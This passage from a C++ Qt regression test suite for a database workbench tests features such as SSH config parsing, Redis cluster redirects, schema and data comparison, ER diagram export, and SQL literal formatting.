                 QStringLiteral("12,34"));
    }

    // W4 (dbeaver#42695): Data Editor initial focus setting persistence & DataPane widget selection
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.dataEditorInitialFocus = QStringLiteral("filter");
        saveApplicationSettings(settingsPath, saved);
        QCOMPARE(loadApplicationSettings(settingsPath).dataEditorInitialFocus, QStringLiteral("filter"));

        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("w4_focus");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.database = QStringLiteral("main");
        tbl.name = tbl.object = QStringLiteral("items");
        quesail::QueryService service;
        DataPane pane(sqlite, tbl, service, [sqlite] { return sqlite; });
        pane.setInitialFocusMode(QStringLiteral("filter"));
        QCOMPARE(pane.initialFocusMode(), QStringLiteral("filter"));
        QCOMPARE(pane.preferredInitialFocusWidget()->objectName(), QStringLiteral("dataFilterValue"));
        pane.setInitialFocusMode(QStringLiteral("grid"));
        QCOMPARE(pane.preferredInitialFocusWidget()->objectName(), QStringLiteral("dataGrid"));
    }

    // W5 & W8 (HeidiSQL#116 + dbeaver#36898 + Sequel-Ace#152): Record form extraction & universal grid match finder
    {
        ResultModel model;
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("doc"), QStringLiteral("html_note")};
        res.columnTypes = {QStringLiteral("INT"), QStringLiteral("JSON"), QStringLiteral("TEXT")};
        res.rows = {
            {1, QStringLiteral("{\"a\":1}"), QStringLiteral("<div>Hello Acme</div>")},
            {2, QStringLiteral("{\"a\":2}"), QStringLiteral("acme plain")},
        };
        model.setResult(res);
        model.setColumnComments({QStringLiteral("编号"), QStringLiteral("文档"), QStringLiteral("说明")});

        const auto fields = quesail::ui::extractRecordFormFields(&model, 0);
        QCOMPARE(fields.size(), 3);
        QCOMPARE(fields.at(0).comment, QStringLiteral("编号"));
        QVERIFY(fields.at(1).isJson);
        QVERIFY(fields.at(2).isHtml);

        const auto ciMatches = quesail::ui::findGridMatches(&model, QStringLiteral("acme"), false, false);
        QCOMPARE(ciMatches.size(), 2);
        QCOMPARE(ciMatches.at(0).row, 0);
        QCOMPARE(ciMatches.at(0).column, 2);
        const auto exactMatches = quesail::ui::findGridMatches(&model, QStringLiteral("1"), false, true);
        QCOMPARE(exactMatches.size(), 1);
    }
}

void WorkbenchRegressionTest::testSprintWBugFixesAndRegressions() {
    // W6 (dbeaver#21394): Parse ~/.ssh/config Host aliases with Include expansion & wildcards skipped
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QDir root(dir.path());
        QFile inc(root.filePath(QStringLiteral("prod.conf")));
        QVERIFY(inc.open(QIODevice::WriteOnly | QIODevice::Text));
        inc.write("Host prod-db\n  HostName 10.20.30.40\n  User ops\n  Port 2222\n  ProxyJump bastion\n");
        inc.close();

        const QString cfg = QStringLiteral(
            "Include prod.conf\n"
            "\n"
            "Host *\n"
            "  ServerAliveInterval 60\n"
            "\n"
            "Host staging-db\n"
            "  HostName 10.10.0.8\n"
            "  User deploy # inline comment\n"
            "  IdentityFile ~/.ssh/id_ed25519\n");

        const auto hosts = quesail::parseOpenSshConfigHosts(cfg, dir.path());
        QCOMPARE(hosts.size(), 2);
        QCOMPARE(hosts.at(0).alias, QStringLiteral("prod-db"));
        QCOMPARE(hosts.at(0).hostName, QStringLiteral("10.20.30.40"));
        QCOMPARE(hosts.at(0).user, QStringLiteral("ops"));
        QCOMPARE(hosts.at(0).port, 2222);
        QCOMPARE(hosts.at(0).proxyJump, QStringLiteral("bastion"));
        QCOMPARE(hosts.at(1).alias, QStringLiteral("staging-db"));
        QCOMPARE(hosts.at(1).user, QStringLiteral("deploy"));
        QVERIFY(hosts.at(1).identityFile.endsWith(QStringLiteral(".ssh/id_ed25519")));
    }

    // W7 (dbeaver#18799 + beekeeper#799 + ardm#1205): Connection group ensure / move / rename / orphan-safe delete
    {
        quesail::WorkspaceProfiles ws;
        quesail::ConnectionProfile p;
        p.id = QStringLiteral("c1");
        p.name = QStringLiteral("MainDB");
        ws.connections = {p};

        const QString gid = quesail::ensureConnectionGroup(ws, QStringLiteral("Production"));
        QVERIFY(!gid.isEmpty());
        QCOMPARE(quesail::ensureConnectionGroup(ws, QStringLiteral("production")), gid);
        QVERIFY(quesail::moveConnectionToGroup(ws, QStringLiteral("c1"), gid));
        QCOMPARE(ws.connections.first().groupId, gid);
        QVERIFY(!quesail::moveConnectionToGroup(ws, QStringLiteral("c1"), QStringLiteral("nonexistent")));
        QVERIFY(quesail::renameConnectionGroup(ws, gid, QStringLiteral("Prod Cluster")));
        QCOMPARE(ws.groups.first().name, QStringLiteral("Prod Cluster"));
        QVERIFY(quesail::removeConnectionGroup(ws, gid));
        QVERIFY(ws.groups.isEmpty());
        QCOMPARE(ws.connections.first().groupId, QString());
    }

    // W9 (beekeeper#389 + dbeaver#6903): Transient disconnect detection & exponential reconnect backoff
    {
        QVERIFY(quesail::isTransientDisconnectError(QStringLiteral("MySQL server has gone away")));
        QVERIFY(quesail::isTransientDisconnectError(QStringLiteral("ORA-03113: end-of-file on communication channel")));
        QVERIFY(quesail::isTransientDisconnectError(QStringLiteral("server closed the connection unexpectedly")));
        QVERIFY(!quesail::isTransientDisconnectError(QStringLiteral("syntax error at or near \"FROM\"")));
        QVERIFY(!quesail::isTransientDisconnectError(QStringLiteral("Access denied for user 'root'")));

        QCOMPARE(quesail::computeReconnectBackoffMs(1, 500, 15000), 500);
        QCOMPARE(quesail::computeReconnectBackoffMs(2, 500, 15000), 1000);
        QCOMPARE(quesail::computeReconnectBackoffMs(4, 500, 15000), 4000);
        QCOMPARE(quesail::computeReconnectBackoffMs(10, 500, 15000), 15000);
    }

    // W10 (primary-mirror#17014 + #5204 + #16150): Indented IN whitespace collapse, Base64 UTF-8 decode, exact decimal text
    {
        const QString indented = QStringLiteral(
            "SELECT * FROM t WHERE id IN (\n    1,\n    2,\n    3\n) AND note = 'keep(\n  newlines\n)'");
        const QString normalized = quesail::normalizeIndentedInListSql(indented);
        QVERIFY(normalized.contains(QStringLiteral("IN (1, 2, 3)")));
        QVERIFY(normalized.contains(QStringLiteral("'keep(\n  newlines\n)'")));

        bool decodedOk = false;
        QCOMPARE(quesail::decodeBase64IfPrintableUtf8(QByteArrayLiteral("5Lit5paH5rWL6K+V"), &decodedOk),
                 QStringLiteral("中文测试"));
        QVERIFY(decodedOk);
        bool binaryOk = true;
        QCOMPARE(quesail::decodeBase64IfPrintableUtf8(QByteArrayLiteral("/+8AAA=="), &binaryOk), QString());
        QVERIFY(!binaryOk);

        QCOMPARE(quesail::formatExactDecimalText(QStringLiteral("1.234567890123456789E+18")),
                 QStringLiteral("1234567890123456789"));
        QCOMPARE(quesail::formatExactDecimalText(QStringLiteral("5e-4")),
                 QStringLiteral("0.0005"));
        QCOMPARE(quesail::formatExactDecimalText(QStringLiteral("98765432109876543210.0123456789")),
                 QStringLiteral("98765432109876543210.0123456789"));
    }
}

void WorkbenchRegressionTest::testSprintXFeatures() {
    // X1 (TablePlus#2447): FK-aware topological ordering for SQL export & drop
    {
        quesail::TableDefinition orderItems;
        orderItems.node.object = QStringLiteral("order_items");
        quesail::TableObject fkItemOrder;
        fkItemOrder.kind = quesail::TableObjectKind::ForeignKey;
        fkItemOrder.name = QStringLiteral("fk_item_order");
        fkItemOrder.referenceTable = QStringLiteral("orders");
        fkItemOrder.enabled = true;
        orderItems.objects << fkItemOrder;

        quesail::TableDefinition orders;
        orders.node.object = QStringLiteral("orders");
        quesail::TableObject fkOrderUser;
        fkOrderUser.kind = quesail::TableObjectKind::ForeignKey;
        fkOrderUser.name = QStringLiteral("fk_order_user");
        fkOrderUser.referenceTable = QStringLiteral("users");
        fkOrderUser.enabled = true;
        orders.objects << fkOrderUser;

        quesail::TableDefinition users;
        users.node.object = QStringLiteral("users");

        const QVector<quesail::TableDefinition> tables{orderItems, orders, users};
        const auto order = quesail::orderTablesForSqlExport(tables);
        QVERIFY(!order.hasCycles);
        QCOMPARE(order.orderedIndices, (QVector<int>{2, 1, 0})); // users -> orders -> order_items
        QCOMPARE(order.dropOrderIndices, (QVector<int>{0, 1, 2}));
    }

    // X2 (TablePlus#1280): Redis Cluster MOVED / ASK redirect parser & bounded hop guard
    {
        const auto moved = quesail::parseRedisClusterRedirect(QStringLiteral("MOVED 3999 127.0.0.1:6381"));
        QVERIFY(moved.isValid());
        QCOMPARE(moved.kind, quesail::RedisClusterRedirectKind::Moved);
        QCOMPARE(moved.slot, 3999);
        QCOMPARE(moved.host, QStringLiteral("127.0.0.1"));
        QCOMPARE(moved.port, 6381);

        const auto ask = quesail::parseRedisClusterRedirect(QStringLiteral("-ASK 12182 [2001:db8::1]:6382"));
        QVERIFY(ask.isValid());
        QCOMPARE(ask.kind, quesail::RedisClusterRedirectKind::Ask);
        QCOMPARE(ask.slot, 12182);
        QCOMPARE(ask.host, QStringLiteral("2001:db8::1"));
        QCOMPARE(ask.port, 6382);

        QVERIFY(quesail::shouldFollowRedisRedirect(0, 5));
        QVERIFY(quesail::shouldFollowRedisRedirect(4, 5));
        QVERIFY(!quesail::shouldFollowRedisRedirect(5, 5));
    }

    // X3 (dbeaver#20964): Schema compare object-kind and wildcard name filters
    {
        quesail::er::Project src, dst;
        quesail::TableDefinition tblOrders, tblUsers, viewOrders;
        tblOrders.node.kind = QStringLiteral("table");
        tblOrders.node.object = QStringLiteral("orders_2026");
        tblUsers.node.kind = QStringLiteral("table");
        tblUsers.node.object = QStringLiteral("users");
        viewOrders.node.kind = QStringLiteral("view");
        viewOrders.node.object = QStringLiteral("orders_summary_v");

        src.add(tblOrders);
        src.add(tblUsers);
        src.add(viewOrders);
        dst.add(tblOrders);

        quesail::SchemaCompareOptions opts;
        opts.includeViews = false;
        opts.nameFilter = QStringLiteral("ord*");
        const auto res = quesail::compareSchemaProjects(src, dst, opts);
        QCOMPARE(res.diffs.size(), 1);
        QCOMPARE(res.diffs.first().objectName, QStringLiteral("orders_2026"));
    }

    // X4 (dbeaver#6215 + Sequel-Ace#2217): ER Diagram Mermaid & Graphviz DOT exporters
    {
        quesail::er::Project proj;
        proj.title = QStringLiteral("Shop Schema");

        quesail::TableDefinition users;
        users.node.object = QStringLiteral("users");
        quesail::TableColumn uId;
        uId.name = QStringLiteral("id");
        uId.type = QStringLiteral("bigint");
        uId.primaryKey = 1;
        users.columns << uId;

        quesail::TableDefinition orders;
        orders.node.object = QStringLiteral("orders");
        quesail::TableColumn oId;
        oId.name = QStringLiteral("id");
        oId.type = QStringLiteral("bigint");
        oId.primaryKey = 1;
        quesail::TableColumn oUid;
        oUid.name = QStringLiteral("user_id");
        oUid.type = QStringLiteral("bigint");
        orders.columns << oId << oUid;
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_orders_user");
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceTable = QStringLiteral("users");
        fk.referenceColumns = {QStringLiteral("id")};
        fk.enabled = true;
        orders.objects << fk;

        proj.add(users);
        proj.add(orders);
        const auto graph = quesail::er::makeGraph(proj);

        const QString mermaid = quesail::er::renderErProjectMermaid(proj, graph);
        QVERIFY(mermaid.startsWith(QStringLiteral("erDiagram")));
        QVERIFY(mermaid.contains(QStringLiteral("bigint id PK")));
        QVERIFY(mermaid.contains(QStringLiteral("bigint user_id FK")));
        QVERIFY(mermaid.contains(QStringLiteral("users ||--o{ orders : \"fk_orders_user\"")));

        const QString dot = quesail::er::renderErProjectDot(proj, graph);
        QVERIFY(dot.contains(QStringLiteral("digraph \"Shop Schema\"")));
        QVERIFY(dot.contains(QStringLiteral("orders -> users [label=\"fk_orders_user\"];")));
    }

    // X5 (pgadmin4#6776): Parallel read-only multi-statement batch planner
    {
        const QString readOnlyBatch = QStringLiteral(
            "SELECT count(*) FROM users;\n"
            "SHOW TABLES;\n"
            "SELECT * FROM orders LIMIT 10;");
        const auto plan = quesail::planParallelReadOnlyBatch(quesail::DatabaseKind::MySQL, readOnlyBatch, 2);
        QVERIFY(plan.eligibleForParallel);
        QCOMPARE(plan.statements.size(), 3);
        QCOMPARE(plan.recommendedWorkers, 2);
        QVERIFY(plan.fallbackReason.isEmpty());
    }

    // X6 (dbeaver#22579): Automation pipeline bundle JSON export/import round-trip
    {
        quesail::AutomationPipeline p1;
        p1.id = QStringLiteral("nightly");
        p1.name = QStringLiteral("Nightly Export");
        quesail::AutomationStep s1;
        s1.id = QStringLiteral("s1");
        s1.name = QStringLiteral("Dump Users");
        s1.connectionId = QStringLiteral("conn_prod");
        s1.sqlOrPath = QStringLiteral("SELECT * FROM users");
        p1.steps << s1;

        const QJsonObject bundle = quesail::exportAutomationPipelinesBundle({p1});
        QStringList warnings;
        const auto imported = quesail::importAutomationPipelinesBundle(bundle, &warnings);
        QCOMPARE(imported.size(), 1);
        QCOMPARE(imported.first().id, QStringLiteral("nightly"));
        QCOMPARE(imported.first().steps.size(), 1);
        QCOMPARE(imported.first().steps.first().connectionId, QStringLiteral("conn_prod"));
        QVERIFY(warnings.isEmpty());
    }

    // X7 (Script folder binding): Longest-prefix folder inheritance & JSON round-trip
    {
        QVector<quesail::ScriptFolderBinding> bindings{
            {QStringLiteral("/work/repo"), QStringLiteral("conn_root"), QStringLiteral("app_dev"), QStringLiteral("public")},
            {QStringLiteral("/work/repo/analytics/"), QStringLiteral("conn_bi"), QStringLiteral("warehouse"), QStringLiteral("mart")}
        };
        const auto json = quesail::serializeScriptFolderBindings(bindings);
        const auto parsed = quesail::parseScriptFolderBindings(json);
        QCOMPARE(parsed.size(), 2);

        const auto biMatch = quesail::resolveScriptFolderBinding(
            QStringLiteral("/work/repo/analytics/daily/kpi.sql"), parsed);
        QVERIFY(biMatch.has_value());
        QCOMPARE(biMatch->profileId, QStringLiteral("conn_bi"));
        QCOMPARE(biMatch->database, QStringLiteral("warehouse"));

        const auto partialSibling = quesail::resolveScriptFolderBinding(
            QStringLiteral("/work/repo2/query.sql"), parsed);
        QVERIFY(!partialSibling.has_value());
    }

    // X8: Column-length clamping (byte vs code-point) & data generation ordering
    {
        quesail::TableColumn oraByteCol;
        oraByteCol.name = QStringLiteral("title");
        oraByteCol.type = QStringLiteral("VARCHAR2(6 BYTE)");
        const QString clampedOra = quesail::clampGeneratedTextForColumn(
            QStringLiteral("你好世界"), oraByteCol, quesail::DatabaseKind::Oracle);
        QCOMPARE(clampedOra, QStringLiteral("你好")); // 2 chars * 3 UTF-8 bytes = 6 bytes

        quesail::TableColumn charCol;
        charCol.name = QStringLiteral("code");
        charCol.type = QStringLiteral("VARCHAR(4)");
        QCOMPARE(quesail::clampGeneratedTextForColumn(
                     QStringLiteral("ABCDEF"), charCol, quesail::DatabaseKind::MySQL),
                 QStringLiteral("ABCD"));

        quesail::TableDefinition parentTbl, childTbl;
        parentTbl.node.object = QStringLiteral("customers");
        childTbl.node.object = QStringLiteral("invoices");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_inv_cust");
        fk.referenceTable = QStringLiteral("customers");
        fk.enabled = true;
        childTbl.objects << fk;
        QCOMPARE(quesail::orderTablesForDataGeneration({childTbl, parentTbl}),
                 (QStringList{QStringLiteral("customers"), QStringLiteral("invoices")}));
    }
}

void WorkbenchRegressionTest::testSprintXBugFixesAndRegressions() {
    // X1 regression: FK cycle detected cleanly without losing tables
    {
        quesail::TableDefinition a, b;
        a.node.object = QStringLiteral("table_a");
        b.node.object = QStringLiteral("table_b");
        quesail::TableObject fkA, fkB;
        fkA.kind = quesail::TableObjectKind::ForeignKey;
        fkA.referenceTable = QStringLiteral("table_b");
        fkA.enabled = true;
        fkB.kind = quesail::TableObjectKind::ForeignKey;
        fkB.referenceTable = QStringLiteral("table_a");
        fkB.enabled = true;
        a.objects << fkA;
        b.objects << fkB;

        const auto order = quesail::orderTablesForSqlExport({a, b});
        QVERIFY(order.hasCycles);
        QCOMPARE(order.orderedIndices.size(), 2);
        QCOMPARE(order.cycleTables.size(), 2);
    }

    // X2 regression: Reject invalid cluster redirect slots/ports and unrelated error lines
    {
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("MOVED 16384 127.0.0.1:6379")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("MOVED 100 127.0.0.1:0")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("ASK 100 127.0.0.1:70000")).isValid());
        QVERIFY(!quesail::parseRedisClusterRedirect(QStringLiteral("ERR syntax error")).isValid());
        QVERIFY(!quesail::shouldFollowRedisRedirect(-1, 5));
        QVERIFY(!quesail::shouldFollowRedisRedirect(5, 5));
    }

    // X5 regression: Unsafe statements force sequential fallback with reason
    {
        const auto writeBatch = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("SELECT 1; UPDATE users SET active = false;"));
        QVERIFY(!writeBatch.eligibleForParallel);
        QCOMPARE(writeBatch.recommendedWorkers, 1);
        QVERIFY(!writeBatch.fallbackReason.isEmpty());

        const auto selectInto = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("SELECT 1; SELECT * INTO tmp_t FROM users;"));
        QVERIFY(!selectInto.eligibleForParallel);

        const auto pragmaSet = quesail::planParallelReadOnlyBatch(
            quesail::DatabaseKind::SQLite,
            QStringLiteral("PRAGMA table_info('users'); PRAGMA foreign_keys = ON;"));
        QVERIFY(!pragmaSet.eligibleForParallel);
    }

    // X6 regression: Warn & ignore sensitive credential fields and duplicate step IDs on import
    {
        const QJsonObject taintedBundle{
            {QStringLiteral("formatVersion"), 1},
            {QStringLiteral("pipelines"), QJsonArray{
                QJsonObject{
                    {QStringLiteral("id"), QStringLiteral("p1")},
                    {QStringLiteral("name"), QStringLiteral("Imported")},
                    {QStringLiteral("password"), QStringLiteral("do-not-trust")},
                    {QStringLiteral("steps"), QJsonArray{
                        QJsonObject{{QStringLiteral("id"), QStringLiteral("dup")}, {QStringLiteral("connectionId"), QStringLiteral("")}},
                        QJsonObject{{QStringLiteral("id"), QStringLiteral("dup")}, {QStringLiteral("connectionId"), QStringLiteral("c2")}}
                    }}
                }
            }}
        };
        QStringList warnings;
        const auto imported = quesail::importAutomationPipelinesBundle(taintedBundle, &warnings);
        QCOMPARE(imported.size(), 1);
        QCOMPARE(imported.first().steps.size(), 2);
        QCOMPARE(imported.first().steps.at(1).id, QStringLiteral("dup_2"));
        QVERIFY(warnings.size() >= 3);
    }

    // X9: Dialect-aware Copy-as-SQL literal formatting for BYTEA / VARBINARY / RAW / BIT
    {
        const QByteArray bytes = QByteArray::fromHex("deadbeef");
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("'\\xdeadbeef'::bytea"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::SQLServer),
                 QStringLiteral("0xdeadbeef"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::Oracle),
                 QStringLiteral("HEXTORAW('deadbeef')"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(bytes, quesail::DatabaseKind::MySQL),
                 QStringLiteral("X'deadbeef'"));
        QCOMPARE(quesail::ui::formatGridSqlLiteral(QByteArray::fromHex("01"), quesail::DatabaseKind::MySQL, QStringLiteral("BIT(1)")),
                 QStringLiteral("0x01"));

        QTableView grid;
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("payload")};
        qr.columnTypes = {QStringLiteral("int4"), QStringLiteral("bytea")};
        qr.rows = {{QVariant(7), QByteArray::fromHex("cafe")}};
        model.setResult(qr);
        grid.setModel(&model);
        grid.setProperty("quesailDialect", int(quesail::DatabaseKind::PostgreSQL));
        grid.setProperty("quesailTableName", QStringLiteral("events"));
        grid.selectRow(0);
        const QString sql = quesail::ui::resultSelectionSqlInsert(&grid);
        QVERIFY(sql.contains(QStringLiteral("'\\xcafe'::bytea")));
    }

    // X10 (TablePlus#3355 + #3334): Header-magic format & local database detection without extensions
    {
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("PAR1xxxx")),
                 quesail::LocalFileFormat::Parquet);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArray("\x50\x4b\x03\x04", 4)),
                 quesail::LocalFileFormat::Xlsx);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("{\"a\":1}\n{\"a\":2}\n")),
                 quesail::LocalFileFormat::Ndjson);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("[{\"a\":1}]")),
                 quesail::LocalFileFormat::Json);
        QCOMPARE(quesail::detectLocalFileFormatFromHeader(QByteArrayLiteral("col1\tcol2\n1\t2\n")),
                 quesail::LocalFileFormat::Tsv);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString sqliteNoExt = dir.filePath(QStringLiteral("dump.dat"));
        {
            QFile f(sqliteNoExt);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArray("SQLite format 3\0header", 22));
        }
        QCOMPARE(quesail::detectLocalDatabaseFileKind(sqliteNoExt), quesail::DatabaseKind::SQLite);

        const QString duckNoExt = dir.filePath(QStringLiteral("analytics.bin"));
        {
            QFile f(duckNoExt);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArray("\x00\x00\x00\x00\x00\x00\x00\x00" "DUCK\x00\x00\x00\x00", 16));
        }
        QCOMPARE(quesail::detectLocalDatabaseFileKind(duckNoExt), quesail::DatabaseKind::DuckDb);
    }
}

void WorkbenchRegressionTest::testSprintYFeatures() {
    // Y1 (dbeaver#21600) + Y8 (dbeaver#6861): OS light/dark theme auto-sync & multi-result layout persistence
    {
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("system"), true), quesail::ui::ThemeMode::Dark);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("system"), false), quesail::ui::ThemeMode::Light);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("auto"), true), quesail::ui::ThemeMode::Dark);
        QCOMPARE(quesail::ui::resolveThemeMode(QStringLiteral("dark"), false), quesail::ui::ThemeMode::Dark);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.themeMode = QStringLiteral("system");
        saved.multiResultLayout = QStringLiteral("vertical");
        saveApplicationSettings(settingsPath, saved);

        const ApplicationSettings loaded = loadApplicationSettings(settingsPath);
        QCOMPARE(loaded.themeMode, QStringLiteral("system"));
        QCOMPARE(loaded.multiResultLayout, QStringLiteral("vertical"));
    }

    // Y2 (dbeaver#9964): UUID primary-key WHERE predicate builder across dialects
    {
        quesail::TableColumn col;
        col.name = QStringLiteral("id");
        col.type = QStringLiteral("uuid");
        const QString sample = QStringLiteral("550E8400-E29B-41D4-A716-446655440000");

        QVERIFY(quesail::isUuidColumnType(col.type));
        QVERIFY(quesail::isUuidColumnType(QStringLiteral("uniqueidentifier")));
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(col, sample, quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("\"id\" = '550e8400-e29b-41d4-a716-446655440000'::uuid"));
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(col, sample, quesail::DatabaseKind::SQLServer),
                 QStringLiteral("[id] = CAST('550e8400-e29b-41d4-a716-446655440000' AS UNIQUEIDENTIFIER)"));

        quesail::TableColumn oraCol;
        oraCol.name = QStringLiteral("guid_col");
        oraCol.type = QStringLiteral("RAW(16)");
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(oraCol, sample, quesail::DatabaseKind::Oracle),
                 QStringLiteral("\"guid_col\" = HEXTORAW('550E8400E29B41D4A716446655440000')"));
    }

    // Y3 (TablePlus#1593): Deep-link quesail:// URI builder & parser
    {
        quesail::DeepLinkTarget target;
        target.action = QStringLiteral("table");
        target.connection = QStringLiteral("prod-pg");
        target.database = QStringLiteral("shop");
        target.schema = QStringLiteral("public");
        target.table = QStringLiteral("orders");
        target.primaryKey = QStringLiteral("42");

        const QString uri = quesail::buildQuesailDeepLink(target);
        QVERIFY(uri.startsWith(QStringLiteral("quesail://table?")));

        QString err;
        const auto parsed = quesail::parseQuesailDeepLink(uri, &err);
        QVERIFY2(parsed.has_value(), qPrintable(err));
        QCOMPARE(parsed->action, QStringLiteral("table"));
        QCOMPARE(parsed->connection, QStringLiteral("prod-pg"));
        QCOMPARE(parsed->database, QStringLiteral("shop"));
        QCOMPARE(parsed->schema, QStringLiteral("public"));
        QCOMPARE(parsed->table, QStringLiteral("orders"));
        QCOMPARE(parsed->primaryKey, QStringLiteral("42"));
    }

    // Y4 (dbeaver#9414): Smart Home (POS1) indentation-toggle navigation in SqlEditor
    {
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 8), 4);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 4), 0);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 0), 4);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("   "), 2), 0);

        SqlEditor editor;
        editor.setPlainText(QStringLiteral("    SELECT id FROM users;"));
        auto cursor = editor.textCursor();
        cursor.setPosition(12);
        editor.setTextCursor(cursor);
        editor.moveCursorSmartHome();
        QCOMPARE(editor.textCursor().positionInBlock(), 4);
        editor.moveCursorSmartHome();
        QCOMPARE(editor.textCursor().positionInBlock(), 0);
    }

    // Y5 (pgadmin4#9090): Valid unencrypted OpenSSH private key preflight check
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString keyPath = dir.filePath(QStringLiteral("id_ed25519"));
        {
            QFile f(keyPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ==\n-----END OPENSSH PRIVATE KEY-----\n");
            f.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        }
        const auto diag = quesail::diagnoseSshPrivateKeyFile(keyPath, false);
        QCOMPARE(diag.code, quesail::SshKeyDiagnosticCode::Ok);
        QVERIFY(diag.usable);
    }

    // Y6 (dbeaver#38133): Fast multi-column result quick filter expression evaluator
    {
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("status"), QStringLiteral("amount"), QStringLiteral("note")};
        res.rows = {
            {1, QStringLiteral("paid"), 150.5, QStringLiteral("VIP order")},
            {2, QStringLiteral("cancelled"), 40.0, QVariant()},
            {3, QStringLiteral("paid"), 80.0, QStringLiteral("normal")},
        };
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("status:paid amount:>100")),
                 (QVector<int>{0}));
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("!cancelled")),
                 (QVector<int>{0, 2}));
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("note:null")),
                 (QVector<int>{1}));
    }

    // Y7 (dbeaver#10235): Environment accent color & WorkspaceTabs per-tab accent binding
    {
        const QColor prodRed = quesail::ui::tabAccentColorForEnvironment(quesail::ConnectionEnvironment::Production, false);
        const QColor unspec = quesail::ui::tabAccentColorForEnvironment(quesail::ConnectionEnvironment::Unspecified, false);
        QVERIFY(prodRed.isValid());
        QVERIFY(!unspec.isValid());

        quesail::ui::WorkspaceTabs tabs;
        auto* pane = new QWidget(&tabs);
        const int idx = tabs.insertWorkspace(pane, QIcon(), QStringLiteral("prod_query"));
        tabs.setTabAccentColor(idx, prodRed);
        QCOMPARE(tabs.tabAccentColor(idx), prodRed);
    }

    // Y9 (TablePlus#1324): Data compare Markdown report formatter
    {
        quesail::DataCompareResult diffRes;
        diffRes.columns = {QStringLiteral("id"), QStringLiteral("status")};
        diffRes.keyColumns = {QStringLiteral("id")};
        diffRes.identicalCount = 10;
        diffRes.differentCount = 1;
        quesail::DataRowDiff d;
        d.kind = quesail::DataRowDiffKind::Different;
        d.keyValues = {101};
        d.sourceValues = {101, QStringLiteral("paid")};
        d.targetValues = {101, QStringLiteral("pending")};
        d.changedColumns = {1};
        diffRes.diffs << d;

        const QString md = quesail::formatDataCompareReportMarkdown(diffRes, QStringLiteral("src_db"), QStringLiteral("dst_db"));
        QVERIFY(md.contains(QStringLiteral("字段差异 1 行")));
        QVERIFY(md.contains(QStringLiteral("status: paid -> pending")));
    }

    // Y10: Query history export to SQL & JSON
    {
        quesail::QueryHistoryEntry entry;
        entry.executedAtUtcMs = 1700000000000LL;
        entry.connectionName = QStringLiteral("Analytics");
        entry.driver = quesail::DatabaseKind::PostgreSQL;
        entry.database = QStringLiteral("warehouse");
        entry.status = quesail::QueryHistoryStatus::Succeeded;
        entry.durationMs = 42;
        entry.sql = QStringLiteral("SELECT count(*) FROM events");

        const QString sql = quesail::exportQueryHistorySql({entry});
        QVERIFY(sql.contains(QStringLiteral("-- [2023-11-14T22:13:20Z] Analytics / warehouse (succeeded, 42 ms)")));
        QVERIFY(sql.contains(QStringLiteral("SELECT count(*) FROM events;")));

        const QJsonDocument doc = QJsonDocument::fromJson(quesail::exportQueryHistoryJson({entry}));
        QVERIFY(doc.isObject());
        QCOMPARE(doc.object().value(QStringLiteral("entries")).toArray().size(), 1);
    }
}

